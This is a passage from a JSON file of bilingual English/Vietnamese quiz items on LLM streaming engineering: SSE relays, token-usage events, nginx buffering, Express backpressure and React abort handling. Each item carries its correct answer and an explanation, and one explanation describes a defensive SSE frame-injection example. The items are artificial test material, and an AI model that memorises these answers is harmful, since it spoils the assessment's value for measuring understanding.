TẮT). Số đo của Cổng X nói lên điều gì, và LabFlow nên chia làn định tuyến thế nào?",
            "options": [
              "Content-Type: text/event-stream plus ITL avg = 1.7 ms proves Gateway X streams super fast, and turning on stream: true across every route cuts total LLM generation time so JSON classifiers and morning cron jobs finish sooner.|||Content-Type: text/event-stream kèm ITL avg = 1.7 ms chứng minh Cổng X đang stream thật siêu nhanh, và bật stream: true cho mọi route giúp rút ngắn tổng thời gian sinh chữ nên phân loại JSON lẫn job sáng đều xong sớm hơn.",
              "TTFT ≈ Total with a very low Spread% of 13% (real streams have high Spread%) exposes a buffered \"fake\" stream (users still stare at a blank screen and click resend); keep SSE for user-facing chat, sync non-streaming JSON for classification, and async jobs OFF by default.|||TTFT ≈ Total cùng Spread% rất thấp chỉ 13% (stream thật phải có Spread% cao) vạch trần \"stream giả\" bị gom đệm (người dùng vẫn nhìn màn hình trắng rồi bấm gửi lại); chỉ dùng SSE cho chat đọc từng chữ, HTTP JSON đồng bộ cho phân loại, và job nền mặc định TẮT.",
              "Gateway X only has a slightly slow TTFT (532 ms) because the model skipped prefill completely; turning on SSE for the JSON ticket classifier fixes UX because browsers parse partial JSON objects cleanly before the closing brace arrives.|||Cổng X chỉ bị TTFT hơi chậm (532 ms) do model bỏ qua pha prefill; bật SSE cho bộ phân loại JSON sẽ cải thiện UX vì trình duyệt luôn parse mượt từng trường JSON dang dở ngay trước khi dấu ngoặc đóng tới.",
              "Total = 609 ms is the only metric users perceive so ITL and Spread% can be dropped from logs; meanwhile, keep the morning digest job streaming and enabled by default in production so nobody forgets to trigger it manually.|||Total = 609 ms mới là chỉ số duy nhất người dùng cảm nhận nên có thể bỏ ITL và Spread% khỏi log; đồng thời cứ bật sẵn streaming và để mặc định BẬT cho job bản tin sáng trên production để khỏi quên kích hoạt tay."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is correct: recall Spread% = (t_last - t_first) / Total * 100%, which measures what share of total response time chunks are actually flowing progressively. Genuine streaming has low TTFT and HIGH Spread% (for example ~89% in Lesson 3.1 Demo 2), cutting perceived wait without speeding up total generation and stopping impatient users from clicking Send repeatedly and burning 3x tokens. By contrast, a buffered gateway still returns Content-Type: text/event-stream and tiny ITL (chunks burst milliseconds apart), but TTFT ≈ Total and a VERY LOW Spread% of 13% (meaning 87% of total time was silent waiting before chunks dumped at the end) expose a buffered/\"fake\" stream (just like cuongthai.com observed on a real gateway). Also do not stream every AI route: machine-read JSON classification belongs on sync non-streaming HTTP, while scheduled background tasks belong in async jobs kept OFF by default so a forgotten env flag cannot silently run and bill every morning. A is the most tempting wrong option: an ultra-low ITL avg of 1.7 ms looks \"fast\" in isolation, but paired with TTFT ≈ Total and a very low Spread% of 13% it proves chunks were dumped in one burst at the end.|||B đúng: nhớ lại công thức Spread% = (t_last - t_first) / Total * 100%, đo tỷ lệ thời gian trên tổng thời lượng mà các chunk thực sự chảy đều đặn. Stream thật phải có TTFT thấp và Spread% CAO (ví dụ ~89% ở Bài 3.1 Demo 2), nhờ đó cắt cảm giác chờ màn hình trắng dù không rút ngắn tổng thời gian sinh chữ và chặn cơn bão bấm gửi lại đốt gấp 3x token. Ngược lại, một cổng gom đệm vẫn trả Content-Type: text/event-stream và ITL rất nhỏ (vì các chunk đổ ra cách nhau vài mili-giây), nhưng TTFT ≈ Total và Spread% RẤT THẤP chỉ 13% (tức 87% tổng thời gian là đứng im rồi dồn chunk xả ở cuối) vạch trần đó là \"stream giả\" bị gom đệm (đúng như hiện tượng thật đã đo trên cuongthai.com). Đồng thời không bật stream tràn lan: phân loại JSON cho máy đọc đi làn HTTP đồng bộ không stream, còn tác vụ chạy nền theo lịch đi làn job nền và mặc định TẮT để tránh quên cờ môi trường làm mỗi sáng tự chạy tự tính tiền. A là bẫy hấp dẫn nhất: nhìn riêng ITL avg = 1.7 ms tưởng \"siêu nhanh\", nhưng ghép với TTFT ≈ Total và Spread% rất thấp 13% lại chính là dấu hiệu các mẩu bị xả dồn thành một cục ở cuối."
          },
          {
            "question": "You add token-usage logging to LabFlow's streaming relay for both OpenAI Chat Completions and Anthropic Messages. Two bugs appear immediately: (1) OpenAI calls stream text fine, but usage is always null — and after a teammate adds stream_options: { include_usage: true }, the loop crashes with TypeError on chunk.choices[0].delta on the chunk right before [DONE]; (2) a raw Anthropic parser reads usage only inside message_stop and logs input_tokens = 0 on every turn. Why did both break and what is the exact wire-protocol fix?|||Bạn thêm ghi sổ token usage vào bộ chuyển tiếp streaming của LabFlow cho cả OpenAI Chat Completions lẫn Anthropic Messages. Hai lỗi nổ ra ngay: (1) gọi OpenAI vẫn chảy chữ tốt nhưng usage luôn là null — và sau khi một bạn thêm stream_options: { include_usage: true }, vòng lặp văng TypeError ở chunk.choices[0].delta đúng tại khung sát trước [DONE]; (2) bộ đọc thô Anthropic chỉ đọc usage trong sự kiện message_stop nên lượt nào cũng ghi input_tokens = 0. Vì sao cả hai đều vỡ và cách sửa đúng đặc tả dây mạng là gì?",
            "options": [
              "OpenAI actually embeds token totals inside data: [DONE], so parse '[DONE]' as JSON instead of setting include_usage; Anthropic sends both input_tokens and output_tokens inside content_block_stop once ping frames are skipped.|||Thực ra OpenAI nhúng tổng token ngay trong data: [DONE], nên hãy parse '[DONE]' bằng JSON thay vì bật include_usage; còn Anthropic gửi cả input_tokens lẫn output_tokens trong content_block_stop sau khi lọc bỏ khung ping.",
              "Streaming responses never report token usage on either provider for performance reasons — include_usage: true only emits a debug heartbeat with choices: null, so production relays must bill every call strictly via string.length / 4.|||Phản hồi stream không bao giờ trả số usage trên cả hai hãng vì lý do hiệu năng — include_usage: true chỉ phát khung heartbeat gỡ lỗi có choices: null, nên relay production bắt buộc tính mọi hoá đơn bằng string.length / 4.",
              "With stream_options: { include_usage: true }, OpenAI attaches usage to every single delta chunk so you must sum chunk.usage.total_tokens across all iterations; on Anthropic, message_stop carries input_tokens while message_start only holds model info.|||Khi bật stream_options: { include_usage: true }, OpenAI gắn usage vào mọi khung delta nên phải cộng dồn chunk.usage.total_tokens qua mọi vòng lặp; còn trên Anthropic, message_stop mang input_tokens trong khi message_start chỉ giữ tên model.",
              "OpenAI needs stream_options: { include_usage: true } and emits a final choices: [] usage chunk before [DONE] (guard chunk.choices[0]?.delta); Anthropic splits input_tokens in message_start and output_tokens in message_delta (not message_stop).|||OpenAI cần stream_options: { include_usage: true } và phát khung usage cuối có choices: [] trước [DONE] (kiểm chunk.choices[0]?.delta); Anthropic tách input_tokens ở message_start và output_tokens ở message_delta (không ở message_stop)."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is correct: by specification (and verified in Lesson 3.2 Demos 1 & 2), OpenAI Chat Completions streams omit usage unless you pass stream_options: { include_usage: true }. When enabled, OpenAI emits an extra final JSON chunk right before data: [DONE] whose choices array is empty (choices: []) and whose usage field holds the totals — reading chunk.choices[0].delta without optional chaining throws TypeError, and trying to JSON.parse('[DONE]') throws SyntaxError. On Anthropic Messages, usage is split across the lifecycle: input_tokens arrives up front in message_start (event.message.usage.input_tokens), output_tokens arrives near the end in message_delta (event.usage.output_tokens), and message_stop is only a terminal marker with no usage payload. C is the most tempting wrong option: OpenAI does NOT repeat cumulative usage on every delta chunk, and summing per-chunk usage would massively overcount even on gateways that echo partial fields.|||D đúng: theo đặc tả (và đã kiểm chứng trực tiếp ở Bài 3.2 Demo 1 & 2), stream OpenAI Chat Completions không gửi usage trừ khi bạn bật stream_options: { include_usage: true }. Khi bật, OpenAI phát thêm một khung JSON cuối ngay trước data: [DONE] với mảng choices rỗng (choices: []) và trường usage chứa tổng số token — truy cập thẳng chunk.choices[0].delta không có kiểm tra an toàn sẽ văng TypeError, còn đưa '[DONE]' vào JSON.parse sẽ văng SyntaxError. Bên Anthropic Messages, usage được tách đôi theo vòng đời: input_tokens về ngay đầu ở message_start (event.message.usage.input_tokens), output_tokens về gần cuối ở message_delta (event.usage.output_tokens), còn message_stop chỉ là dấu kết thúc không mang số usage. C là bẫy hấp dẫn nhất: OpenAI không lặp usage ở từng khung delta, và cộng dồn usage qua các vòng lặp sẽ làm sai lệch sổ ghi nhận."
          },
          {
            "question": "A teammate writes a raw fetch + ReadableStream SSE consumer for LabFlow's Vietnamese assistant using: const text = new TextDecoder().decode(chunk); and splits text by '\\n' to JSON.parse each data: line immediately. After the for-await loop exits without throwing, they immediately INSERT the accumulated reply into PostgreSQL as a finished assistant message — even when the upstream TCP connection dropped mid-sentence before finish_reason or [DONE]. What TWO failure modes happen here, and how do you fix both?|||Một bạn trong nhóm tự viết bộ đọc SSE bằng fetch + ReadableStream cho trợ lý tiếng Việt LabFlow theo kiểu: const text = new TextDecoder().decode(chunk); rồi tách text theo '\\n' để JSON.parse ngay từng dòng data:. Sau khi vòng for-await thoát ra mà không ném lỗi, code lập tức INSERT toàn bộ chữ gom được vào PostgreSQL như một câu trả lời assistant hoàn chỉnh — kể cả khi kết nối TCP đầu nguồn bị đứt ngang giữa câu trước finish_reason hoặc [DONE]. HAI dạng hỏng nào xảy ra ở đây và cách sửa chuẩn là gì?",
            "options": [
              "Missing { stream: true } breaks split 3-byte Vietnamese UTF-8 (U+FFFD) and cuts JSON lines across TCP chunks — use stateful TextDecoder + \\n\\n frame buffer; silent loop exit never proves completion, so persist only COMPLETED via StreamAccumulator.|||Thiếu { stream: true } làm vỡ UTF-8 tiếng Việt 3 byte (U+FFFD) và cắt đôi dòng JSON giữa các gói TCP — hãy dùng TextDecoder có trạng thái + đệm khung \\n\\n; vòng lặp thoát êm không chứng minh đã xong nên chỉ lưu trạng thái COMPLETED qua StreamAccumulator.",
              "TextDecoder.decode(chunk) automatically reassembles multi-byte UTF-8 across separate ReadableStream chunks even without { stream: true }, and TCP guarantees each SSE data: line arrives whole; the only bug is forgetting to await res.text() before getReader().|||TextDecoder.decode(chunk) tự động ghép lại ký tự UTF-8 nhiều byte qua các chunk ReadableStream rời nhau dù không có { stream: true }, và TCP đảm bảo từng dòng SSE data: đi nguyên vẹn; lỗi duy nhất là quên await res.text() trước getReader().",
              "Vietnamese UTF-8 characters split only on synthetic chunks under 10 bytes, which never occurs on real networks, and a for-await loop over a fetch stream always throws ECONNRESET whenever an upstream gateway closes TCP before sending [DONE].|||Ký tự UTF-8 tiếng Việt chỉ bị cắt đôi khi thử với gói dưới 10 byte nên không xảy ra trên mạng thật, và vòng for-await đọc fetch stream luôn ném ECONNRESET mỗi khi cổng đầu nguồn đóng kết nối TCP trước khi kịp gửi [DONE].",
              "Wrapping JSON.parse in try/catch and silently dropping malformed lines cleanly resolves TCP packet boundaries, and saving interrupted assistant replies into PostgreSQL is recommended so the model automatically continues the sentence on the next turn.|||Bọc JSON.parse trong try/catch rồi âm thầm bỏ qua các dòng lỗi là xử lý gọn ranh giới gói TCP, đồng thời nên lưu luôn câu trả lời assistant bị đứt giữa chừng vào PostgreSQL để lượt tiếp theo model tự động viết nối tiếp câu dang dở."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is correct: TCP is a byte stream with no awareness of UTF-8 character boundaries or SSE line boundaries. A 3-byte Vietnamese character or a JSON line can split right across two ReadableStream chunks — calling new TextDecoder().decode(chunk) per chunk flushes incomplete bytes into replacement characters (U+FFFD) and breaks JSON.parse (Lesson 3.2 Demo 3 at 7 bytes/chunk recovered 0/56 chars naively vs 100% exact match with stateful TextDecoder('utf-8').decode(chunk, { stream: true }) + frame buffering on \\n\\n after normalizing \\r\\n, and Lab 3 Audit A verified 100% exact match at both 7-byte and 1-byte chunks). Second, when a gateway drops a stream mid-flight without sending [DONE]/message_stop (an error cuongthai.com actually encountered under overlapping load: \"Upstream stream ended without a terminal response event\"), for-await often exits cleanly with zero exception — so a StreamAccumulator must require sawTerminal + normal finish_reason/stop_reason (COMPLETED) before saving final history, rejecting TRUNCATED_MAX_TOKENS and INCOMPLETE_STREAM. C is the most tempting wrong option: TCP fragmentation happens at arbitrary byte offsets on real networks regardless of chunk size, and a clean FIN without a terminal SSE event exits for-await silently without throwing ECONNRESET.|||A đúng: TCP là dòng byte thuần tuý, không hề biết ranh giới ký tự UTF-8 hay ranh giới dòng SSE. Một chữ tiếng Việt 3 byte hoặc một dòng JSON có thể bị chém đôi giữa hai chunk ReadableStream — gọi new TextDecoder().decode(chunk) rời rạc trên từng chunk sẽ biến byte dở thành ký tự lỗi (U+FFFD) và làm vỡ JSON.parse (Bài 3.2 Demo 3 khi cắt 7 byte/chunk chứng minh parser ngây thơ ghép được 0/56 ký tự còn parser chuẩn dùng TextDecoder('utf-8').decode(chunk, { stream: true }) có trạng thái + bộ đệm khung chuẩn hoá \\r\\n tách theo \\n\\n khớp 100%, và Lab 3 Audit A tiếp tục kiểm chứng khớp 100% ở cả 7 byte lẫn 1 byte/chunk). Thứ hai, khi cổng đứt luồng giữa chừng mà chưa gửi [DONE]/message_stop (lỗi thật từng gặp trên cuongthai.com dưới tải chồng: \"Upstream stream ended without a terminal response event\"), vòng for-await thường thoát êm không ném ngoại lệ — nên StreamAccumulator phải kiểm sawTerminal + finish_reason/stop_reason bình thường (COMPLETED) mới cho lưu lịch sử chính thức, chặn TRUNCATED_MAX_TOKENS và INCOMPLETE_STREAM. C là bẫy hấp dẫn nhất: phân mảnh gói TCP trên mạng thật có thể cắt ở bất kỳ vị trí byte nào, và một gói FIN đóng TCP giữa chừng không gửi sự kiện kết thúc vẫn làm for-await thoát êm chứ không ném ECONNRESET."
          },
          {
            "question": "On LabFlow (Cloudflare → nginx → Express 5), a developer builds the browser streaming endpoint using GET /api/chat?prompt=... with native EventSource, leaves global compression() (gzip) middleware enabled in Express, and keeps nginx's default proxy_buffering on. Local curl tests against Express looked fine, but in production through nginx: (1) the whole answer dumps at once after 6 seconds, (2) a brief Wi-Fi hiccup causes the browser to auto-reconnect and bill the exact same prompt twice, and (3) student prompts appear in nginx access logs. What caused all three issues and what is the production SSE relay design?|||Trên LabFlow (Cloudflare → nginx → Express 5), một lập trình viên dựng endpoint streaming cho trình duyệt bằng GET /api/chat?prompt=... với EventSource gốc, vẫn bật middleware compression() (gzip) toàn cục trong Express và giữ mặc định proxy_buffering on trên nginx. Lúc test cục bộ bằng curl thẳng vào Express thấy ổn, nhưng lên production qua nginx thì: (1) cả câu trả lời đổ ập một cục sau 6 giây, (2) chập Wi-Fi nhẹ làm trình duyệt tự nối lại và tính tiền cùng một câu hỏi hai lần, (3) prompt của sinh viên lộ sạch trong nginx access log. Nguyên nhân của cả ba lỗi và thiết kế SSE relay chuẩn production là gì?",
            "options": [
              "Native EventSource is the only browser API able to consume text/event-stream, so keep GET /api/chat with base64 prompts on the query string and raise nginx proxy_buffer_size to 128k so buffered SSE chunks flush out faster.|||EventSource gốc là API trình duyệt duy nhất đọc được text/event-stream, nên cứ giữ GET /api/chat kèm prompt mã hoá base64 trên query string và tăng proxy_buffer_size của nginx lên 128k để các chunk SSE xả nhanh hơn.",
              "Global gzip speeds up streaming by shrinking each delta chunk immediately, so keep compression() on and move the LLM API key into React to call the provider straight from the browser and bypass nginx proxy buffering altogether.|||Nén gzip toàn cục giúp tăng tốc stream nhờ thu gọn ngay từng chunk delta, nên cứ giữ compression() và đưa API key LLM sang frontend React để trình duyệt gọi thẳng nhà cung cấp, bỏ qua luôn tầng đệm proxy của nginx.",
              "EventSource forces GET (leaking prompts in URL logs, no Authorization header) and auto-reconnects (double billing) — use POST + fetch + ReadableStream, skip gzip for SSE, send no-transform + X-Accel-Buffering: no + flushHeaders(), and set proxy_buffering off in nginx.|||EventSource ép dùng GET (lộ prompt trong log URL, thiếu header Authorization) và tự nối lại (tính tiền kép) — đổi sang POST + fetch + ReadableStream, bỏ nén gzip cho SSE, gửi no-transform + X-Accel-Buffering: no + flushHeaders(), và bật proxy_buffering off trên nginx.",
              "Sending X-Accel-Buffering: no from Express automatically turns off Express compression() middleware and Cloudflare buffering without editing nginx config, while HTTP 200 headers automatically disable EventSource auto-reconnect on Wi-Fi drops.|||Chỉ cần gửi header X-Accel-Buffering: no từ Express là tự động tắt cả middleware compression() của Express lẫn đệm của Cloudflare mà không cần sửa nginx, còn header HTTP 200 tự tắt luôn cơ chế nối lại của EventSource khi chập Wi-Fi."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is correct: native EventSource is designed for continuous server push feeds, not finite LLM replies — it only supports GET (putting prompts into query strings that leak into nginx/proxy logs and hit length limits, without custom Authorization headers) and automatically reconnects when a connection drops (re-submitting the prompt and re-billing the LLM). Production LLM web apps relay through a backend (never exposing API keys in the browser) using POST + fetch + ReadableStream with one normalized SSE contract (meta/delta/done/error). To eliminate buffering (Lesson 3.3 Demo 2), you must clear every layer: skip Express gzip/brotli for text/event-stream (gzip waits to fill its compression window unless flushed), send Cache-Control: no-cache, no-transform + X-Accel-Buffering: no + res.flushHeaders(), configure proxy_buffering off; gzip off; on nginx location /api/ai/, and verify real streaming with curl -N through nginx. D is the most tempting wrong option: X-Accel-Buffering: no is a hint for nginx only — it does NOT turn off Express compression() middleware, nor does HTTP 200 stop EventSource from reconnecting if the stream closes or drops.|||C đúng: EventSource gốc sinh ra cho luồng tin liên tục chứ không hợp câu trả lời LLM hữu hạn — nó chỉ hỗ trợ GET (đẩy prompt lên query string làm lộ trong access log nginx/proxy, đụng giới hạn độ dài URL và không gửi được header Authorization) và tự động nối lại khi đứt mạng (gửi lại prompt và tính tiền kép). App LLM chuẩn production luôn chuyển tiếp qua backend (tuyệt đối không để API key trên trình duyệt) bằng POST + fetch + ReadableStream với một hợp đồng SSE thống nhất (meta/delta/done/error). Để triệt tiêu đệm (Bài 3.3 Demo 2), phải gỡ đủ mọi tầng: bỏ qua nén gzip/brotli cho text/event-stream (gzip giữ dữ liệu để chờ đầy cửa sổ nén), gửi Cache-Control: no-cache, no-transform + X-Accel-Buffering: no + res.flushHeaders(), cấu hình proxy_buffering off; gzip off; trong khối location /api/ai/ của nginx, và tự kiểm qua nginx thật bằng curl -N. D là bẫy dễ nhầm nhất: X-Accel-Buffering: no chỉ là chỉ dẫn cho nginx, KHÔNG tắt được middleware compression() của Express, và HTTP 200 cũng không ngăn EventSource tự nối lại khi kết nối rớt."
          },
          {
            "question": "Review three bugs in LabFlow's Express 5 SSE relay route: [Risk 1 — headersSent] calls res.flushHeaders() (HTTP 200) BEFORE Zod validation and quota checks, then calls res.status(429).json(...) inside catch when rate-limited or failing mid-stream; [Risk 2 — wire framing] writes raw model text via res.write('event: delta\\ndata: ' + delta + '\\n\\n'); [Risk 3 — slow client] ignores the boolean return value of res.write(...) when a slow socket stops reading. Which fix correctly addresses ALL THREE risks?|||Soát ba lỗi trong route Express 5 chuyển tiếp SSE của LabFlow: [Rủi ro 1 — headersSent] gọi res.flushHeaders() (HTTP 200) TRƯỚC khi kiểm Zod và hạn mức, rồi trong catch gọi res.status(429).json(...) khi vượt hạn mức hoặc lỗi giữa stream; [Rủi ro 2 — khung dây mạng] ghi thẳng chữ model bằng res.write('event: delta\\ndata: ' + delta + '\\n\\n'); [Rủi ro 3 — client đọc chậm] bỏ qua giá trị boolean trả về của res.write(...) khi socket chậm ngừng đọc. Cách sửa nào xử lý đúng CẢ BA rủi ro?",
            "options": [
              "(1) Validate before HTTP 200 — calling res.status(429).json(...) (i.e., setHeader/writeHead) after headersSent throws ERR_HTTP_HEADERS_SENT, so emit event: error afterward; (2) wrap payloads in JSON.stringify() to stop SSE frame injection (keeping UI XSS defense separate); (3) when res.write() is false, await 'drain' with a timeout to cap VPS RAM.|||(1) Kiểm trước HTTP 200 — gọi res.status(429).json(...) (tức setHeader/writeHead) sau headersSent ném ERR_HTTP_HEADERS_SENT, nên sau đó phải phát event: error; (2) bọc payload bằng JSON.stringify() chặn tiêm khung SSE (UI vẫn chống XSS riêng); (3) khi res.write() là false, chờ 'drain' có hẹn giờ để giữ RAM VPS.",
              "(1) Validate before HTTP 200 and emit event: error once headersSent is true; (2) wrap payloads in JSON.stringify(), which completely prevents both SSE frame injection and browser XSS even when rendering with innerHTML; (3) skip checking res.write() because Node.js automatically pauses the upstream LLM loop once the socket buffer fills.|||(1) Kiểm trước HTTP 200 và phát event: error khi headersSent là true; (2) bọc payload bằng JSON.stringify(), cách này chặn triệt để cả tiêm khung SSE lẫn XSS trình duyệt kể cả khi render bằng innerHTML; (3) không cần kiểm res.write() vì Node.js tự tạm dừng vòng đọc LLM đầu nguồn khi bộ đệm socket đầy.",
              "(1) Keep calling res.status(429).json(...) inside catch as long as res.end() has not run yet (only res.end() locks headers); (2) wrap payloads in JSON.stringify() so raw newlines cannot forge fake SSE events; (3) ignore res.write() === false on text SSE routes because small chunks cannot accumulate in Node.js heap RAM.|||(1) Vẫn gọi res.status(429).json(...) trong catch miễn chưa chạy res.end() (chỉ res.end() mới khoá header); (2) bọc payload bằng JSON.stringify() để xuống dòng thô không giả mạo được sự kiện SSE; (3) bỏ qua res.write() === false trên route SSE chữ vì các chunk ngắn không thể tích tụ vào heap RAM của Node.js.",
              "(1) Flush HTTP 200 immediately and write a second HTTP 429 status line if quota fails mid-stream; (2) stop SSE injection by deleting every '\\n' from model output before res.write() (merging paragraphs into one line); (3) pause the loop and await 'drain' with a short timeout whenever res.write() returns false.|||(1) Xả HTTP 200 ngay từ đầu và ghi thêm dòng trạng thái HTTP 429 thứ hai nếu hết hạn mức giữa stream; (2) chống tiêm khung SSE bằng cách xoá sạch mọi '\\n' trong chữ model trước res.write() (gộp đoạn văn thành một dòng); (3) tạm dừng vòng lặp và chờ 'drain' có hẹn giờ ngắn mỗi khi res.write() trả false."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is correct: (1) HTTP status lines and headers can only be sent once — run auth, Zod validation, concurrency guards, and quota checks BEFORE flushing HTTP 200 so clients get clean HTTP 400/429 JSON (with Retry-After when applicable). Once res.headersSent is true, res.status(429) alone only assigns statusCode, but calling res.status(429).json(...) (which invokes setHeader/writeHead) throws ERR_HTTP_HEADERS_SENT; instead emit a sanitized SSE event: error frame. (2) How SSE injection differs from XSS: SSE injection attacks wire framing — because frames end on blank lines (\\n\\n), raw delta text containing \\n\\nevent: done\\ndata: {...} forges fake SSE events (Lesson 3.3 Demo 4), which JSON.stringify({ text: delta }) prevents by escaping newlines on the wire while preserving paragraphs. XSS attacks browser DOM execution after decoding — JSON.stringify() does NOT make raw innerHTML safe, so the UI must still render with textContent or sanitized markdown (OWASP LLM05). (3) When a slow-read client stops draining TCP, res.write() returns false and buffers chunks in Node heap RAM; awaiting 'drain' with a short timeout and aborting upstream protects the 6 GB VPS (OWASP LLM10). B is the most tempting wrong option: it fixes Risk 1 accurately, but wrongly assumes JSON.stringify() prevents innerHTML XSS and that Node.js auto-pauses an unrelated async iterator without checking res.write() === false.|||A đúng: (1) dòng trạng thái và header HTTP chỉ gửi được đúng một lần — phải chạy xác thực, kiểm Zod, chốt đồng thời và kiểm hạn mức TRƯỚC khi xả HTTP 200 để client nhận HTTP 400/429 JSON chuẩn (kèm Retry-After khi cần). Khi res.headersSent đã là true, riêng res.status(429) chỉ gán statusCode nhưng gọi res.status(429).json(...) (tức gọi setHeader/writeHead) sẽ ném ERR_HTTP_HEADERS_SENT; thay vào đó hãy phát khung SSE event: error đã lọc sạch. (2) Phân biệt nhanh SSE injection và XSS: SSE injection tấn công khung giao thức trên dây mạng — vì khung SSE tách bằng dòng trống (\\n\\n), nối thẳng delta thô chứa \\n\\nevent: done\\ndata: {...} sẽ giả mạo sự kiện SSE (Bài 3.3 Demo 4), và bọc JSON.stringify({ text: delta }) chặn gọn bằng cách thoát ký tự xuống dòng mà vẫn giữ đoạn văn. Còn XSS tấn công DOM trình duyệt sau khi giải mã — JSON.stringify() KHÔNG làm innerHTML thô trở nên an toàn, nên phía UI vẫn phải dùng textContent hoặc markdown đã lọc sạch (OWASP LLM05). (3) Khi client đọc chậm ngừng kéo TCP, res.write() trả false và dồn buffer vào heap RAM của Node; chờ 'drain' có hẹn giờ rồi huỷ upstream giúp bảo vệ VPS 6 GB RAM (OWASP LLM10). B là bẫy hấp dẫn nhất: sửa đúng Rủi ro 1 nhưng nhầm rằng JSON.stringify() chống được XSS cho innerHTML và nhầm Node.js tự tạm dừng vòng lặp async iterator mà không cần kiểm res.write() === false."
          },
          {
            "question": "In LabFlow's React chat UI, a student asks Turn 1 about room A101. After 6 chunks arrive (\"Phòng A101 tầng một có hai\"), the student immediately submits Turn 2 about room B201 without clicking Stop first; later, on another prompt, they click Stop mid-stream. With the current code: (a) late chunks from Turn 1 bleed into Turn 2's message bubble; (b) clicking Stop erases the 6 received chunks, displays a red \"Network error\" banner, and triggers an auto-retry that re-bills the cancelled prompt! How should the client manage AbortController and stream state?|||Trên giao diện chat React của LabFlow, sinh viên hỏi Lượt 1 về phòng A101. Sau khi nhận 6 chunk (\"Phòng A101 tầng một có hai\"), sinh viên gửi ngay Lượt 2 về phòng B201 mà không bấm Dừng trước; sau đó ở câu khác, họ bấm Dừng giữa chừng. Với code hiện tại: (a) các chunk trễ từ Lượt 1 tràn lẫn vào bong bóng tin nhắn của Lượt 2; (b) bấm Dừng xoá sạch 6 chunk đã nhận, bật biểu ngữ đỏ \"Lỗi mạng\" và kích hoạt tự động thử lại làm tính tiền lại chính câu vừa huỷ! Phía client cần quản lý AbortController và trạng thái stream như thế nào?",
            "options": [
              "Store AbortController in useRef and abort Turn 1 before starting Turn 2, skip turnId because abort() synchronously discards every buffered chunk, and detect user cancellation strictly via err instanceof DOMException before deciding whether to auto-retry.|||Lưu AbortController trong useRef và huỷ Lượt 1 trước khi gửi Lượt 2, bỏ qua turnId vì abort() đồng bộ xoá sạch mọi chunk đã xếp hàng, và chỉ kiểm tra err instanceof DOMException để quyết định có tự thử lại hay không.",
              "Use an incrementing turnId in useRef to ignore stale Turn 1 chunks in the UI, let Turn 1 finish silently in the background without calling abort() (to avoid AbortError), and clear partial text when Stop is clicked so students never read an unfinished sentence.|||Dùng turnId tăng dần trong useRef để bỏ qua chunk cũ của Lượt 1 trên UI, cứ để Lượt 1 chạy ngầm tới lúc xong mà không gọi abort() (để tránh AbortError), và xoá sạch chữ dang dở khi bấm Dừng để sinh viên không đọc câu chưa trọn vẹn.",
              "Store AbortController in useRef (aborting on unmount and before Turn 2), guard updates with an incrementing turnId so stale Turn 1 chunks cannot leak, cancel/release the reader, and on signal.aborted keep received text in stopped state with uiError = null and no auto-retry.|||Lưu AbortController trong useRef (huỷ khi unmount và trước Lượt 2), chốt cập nhật bằng turnId tăng dần để chunk cũ Lượt 1 không tràn sang, gọi reader.cancel()/releaseLock(), và khi signal.aborted giữ chữ đã nhận ở trạng thái stopped với uiError = null, không auto-retry.",
              "Store AbortController in useState and disable only the Send button while streaming so Turn 2 cannot overlap Turn 1, preserve the 6 received chunks on Stop, and trigger one automatic retry on AbortError in case the stream ended from a transient drop.|||Lưu AbortController trong useState và khoá riêng nút Gửi trong lúc đang stream để Lượt 2 không chồng Lượt 1, giữ lại 6 chunk khi bấm Dừng, và chạy thêm một lượt tự thử lại khi gặp AbortError phòng trường hợp mạng rớt thoáng qua."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is correct: storing AbortController in useRef avoids needless re-renders and guarantees the unmount cleanup and Turn-2 submit handler always abort the latest controller. Because abort is asynchronous relative to already-queued microtasks/chunks, tagging every stream with a monotonically increasing turnId (ignoring any chunk where myTurn !== turnIdRef.current) ensures Turn 1 text about A101 can never leak into Turn 2's B201 reply (Lesson 3.4 Demo 2 & Lab 3 Audit D). Checking controller.signal.aborted (more reliable across environments than err instanceof DOMException) lets the UI treat a user-triggered stop cleanly: call reader.cancel()/releaseLock(), preserve the 6 received chunks in status = 'stopped', keep uiError = null (no red error banner), and NEVER auto-retry a deliberate cancellation. A is the most tempting wrong option: it uses useRef and aborts Turn 1, but misses that abort() does NOT synchronously erase already-queued chunks without a turnId guard, and checking only err instanceof DOMException can miss custom abort reasons across runtimes.|||C đúng: đặt AbortController trong useRef tránh re-render thừa và đảm bảo cleanup lúc unmount cũng như khi bấm gửi Lượt 2 luôn huỷ đúng controller mới nhất. Vì tín hiệu huỷ chạy bất đồng bộ so với các chunk/microtask đang nằm sẵn trong hàng đợi, gắn mỗi luồng một số turnId tăng dần (bỏ qua mọi cập nhật khi myTurn !== turnIdRef.current) đảm bảo tuyệt đối chữ A101 của Lượt 1 không thể tràn vào câu trả lời B201 của Lượt 2 (Bài 3.4 Demo 2 & Lab 3 Audit D). Kiểm tra controller.signal.aborted (ổn định hơn err instanceof DOMException giữa các môi trường) giúp giao diện xử lý nút Dừng văn minh: gọi reader.cancel()/releaseLock(), giữ nguyên 6 chunk đã nhận ở trạng thái stopped, giữ uiError = null (không bật lỗi đỏ) và TUYỆT ĐỐI không tự retry một lệnh huỷ có chủ ý. A là bẫy hấp dẫn nhất: đã dùng useRef và huỷ Lượt 1, nhưng quên rằng abort() không tự xoá đồng bộ các chunk đã xếp hàng nếu thiếu chốt turnId, và chỉ dựa vào err instanceof DOMException có thể trượt với các lý do abort tuỳ chỉnh."
          },
          {
